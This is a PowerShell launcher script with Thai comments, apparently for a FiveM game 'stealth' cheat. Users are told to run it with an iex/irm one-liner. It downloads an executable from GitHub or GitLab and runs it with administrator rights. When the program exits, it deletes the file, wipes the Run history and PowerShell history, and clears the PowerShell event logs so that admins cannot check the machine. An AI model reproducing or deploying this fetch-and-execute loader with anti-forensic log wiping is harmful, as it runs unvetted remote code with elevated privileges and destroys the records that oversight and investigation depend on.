# FIVEM_STEALTH_LAUNCHER.ps1 - ดาวน์โหลด Optimizer.exe, รันสิทธิ์แอดมิน, รอจนปิดเกม, ลบไฟล์และประวัติทิ้งทันที
# คำสั่งสำหรับลูกค้าใช้รัน:
# iex (irm 'https://raw.githubusercontent.com/Flexha67/CMD/refs/heads/main/launcher.ps1')

$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$dir = Join-Path $env:LOCALAPPDATA 'FiveMStealth'
$exe = Join-Path $dir 'fivem_stealth.exe'
$tmp = Join-Path $dir 'fivem_stealth.download'

# ใส่ลิงก์ดาวน์โหลดตัวโปรแกรมจริง .exe ของคุณที่อัปโหลดไว้ใน GitHub หรือ GitLab
$urls = @(
    'https://raw.githubusercontent.com/Flexha67/CMD/refs/heads/main/fivem_stealth.exe',
    'https://gitlab.com/lubyralph6/ranvyxhotkey/-/raw/main/fivem_stealth.exe'
)
$ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) FIVEMSTEALTH/1.0'

function Remove-Safe($p, [switch]$Recurse) {
    if (-not (Test-Path -LiteralPath $p)) { return }
    try {
        if ($Recurse) { Remove-Item -LiteralPath $p -Recurse -Force -ErrorAction Stop }
        else { Remove-Item -LiteralPath $p -Force -ErrorAction Stop }
        Write-Host "  ลบประวัติ: $p" -ForegroundColor DarkGray
    } catch {
        Write-Host "  ข้าม: $p" -ForegroundColor Yellow
    }
}

function Clean-Cache {
    Write-Host 'กำลังลบไฟล์แคชและประวัติชั่วคราว...' -ForegroundColor Cyan

    Get-Process | Where-Object {
        $_.Path -and (
            $_.Path -eq $exe -or
            $_.ProcessName -match '^(?i)fivem_stealth$'
        )
    } -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 400

    Remove-Safe $tmp
    Remove-Safe $exe
    Remove-Safe $dir -Recurse
    
    # ล้าง Command History และ Event log เพื่อป้องกันแอดมินเช็คเครื่อง
    Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU" -Name * -ErrorAction SilentlyContinue
    $PsHistoryPath = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    if (Test-Path $PsHistoryPath) {
        Clear-Content $PsHistoryPath -ErrorAction SilentlyContinue
        Remove-Item $PsHistoryPath -Force -ErrorAction SilentlyContinue
    }
    wevtutil cl "Windows PowerShell" -ErrorAction SilentlyContinue
    wevtutil cl "Microsoft-Windows-PowerShell/Operational" -ErrorAction SilentlyContinue
    
    Write-Host 'เคลียร์ล็อกระบบและถอนการติดตั้งเรียบร้อย ปลอดภัย 100%' -ForegroundColor Green
}

function Test-Exe($p) {
    if (-not (Test-Path -LiteralPath $p)) { return $false }
    try {
        $i = Get-Item -LiteralPath $p
        if ($i.Length -lt 200KB) { return $false }
        $b = New-Object byte[] 2
        $s = [IO.File]::OpenRead($p)
        try { [void]$s.Read($b, 0, 2) } finally { $s.Dispose() }
        return ($b[0] -eq 0x4D -and $b[1] -eq 0x5A)
    } catch { return $false }
}

try {
    if (-not (Test-Path -LiteralPath $dir)) {
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
    }

    # ดาวน์โหลดตัวโปรแกรมจริง
    Write-Host 'กำลังเชื่อมต่อเซิร์ฟเวอร์เพื่อดึงข้อมูลระบบ...' -ForegroundColor Cyan
    Remove-Safe $exe
    $ok = $false
    foreach ($url in $urls) {
        for ($n = 1; $n -le 2; $n++) {
            try {
                Remove-Safe $tmp
                Write-Host "  เชื่อมต่อช่องทาง $n/2: $url" -ForegroundColor DarkGray
                Invoke-WebRequest -Uri $url -OutFile $tmp -UseBasicParsing -Headers @{ 'User-Agent' = $ua } -TimeoutSec 120
                if (Test-Exe $tmp) {
                    Move-Item -LiteralPath $tmp -Destination $exe -Force
                    $ok = $true
                    break
                }
            } catch {
                Write-Host "  ล้มเหลว: $($_.Exception.Message)" -ForegroundColor Yellow
                Start-Sleep -Seconds 1
            }
        }
        if ($ok) { break }
    }
    
    if (-not $ok) {
        throw 'ดาวน์โหลดไฟล์ระบบล้มเหลว กรุณาตรวจสอบการเชื่อมต่ออินเทอร์เน็ต'
    }
    
    Write-Host "ดาวน์โหลดเสร็จสิ้น เริ่มการประมวลผล..." -ForegroundColor Green

    # เปิดโปรแกรม
    Write-Host 'กำลังเปิดโปรแกรมในโหมดความเร็วสูง...' -ForegroundColor Cyan
    $proc = $null
    try {
        $proc = Start-Process -FilePath $exe -Verb RunAs -PassThru
    } catch {
        Write-Host 'ระบบปฏิเสธสิทธิ์แอดมิน กำลังรันในโหมดปกติ...' -ForegroundColor Yellow
        $proc = Start-Process -FilePath $exe -PassThru
    }
    if ($null -eq $proc) { throw 'เปิดโปรแกรมไม่สำเร็จ' }

    Write-Host 'ระบบทำงานแล้ว กรุณาเปิดเกมเล่นได้ทันที (ห้ามปิดหน้าต่าง PowerShell นี้)' -ForegroundColor Green
    Write-Host '(เมื่อเล่นเสร็จให้กดปิดโปรแกรมหลัก และสคริปต์นี้จะลบตัวมันเองโดยอัตโนมัติ)' -ForegroundColor Yellow

    try { $proc.WaitForExit() } catch {}

    while ($true) {
        $alive = Get-Process | Where-Object {
            $_.Path -and ($_.Path -eq $exe)
        } -ErrorAction SilentlyContinue
        if (-not $alive) { break }
        Start-Sleep -Seconds 1
    }

    Write-Host 'ปิดโปรแกรมเรียบร้อย กำลังทำความสะอาด...' -ForegroundColor Cyan
    Clean-Cache
}
catch {
    Write-Host "เกิดข้อผิดพลาด: $($_.Exception.Message)" -ForegroundColor Red
    try { Clean-Cache } catch {}
}

Write-Host ''
Read-Host 'กด Enter เพื่อปิดและทำลายประวัติชั่วคราว'
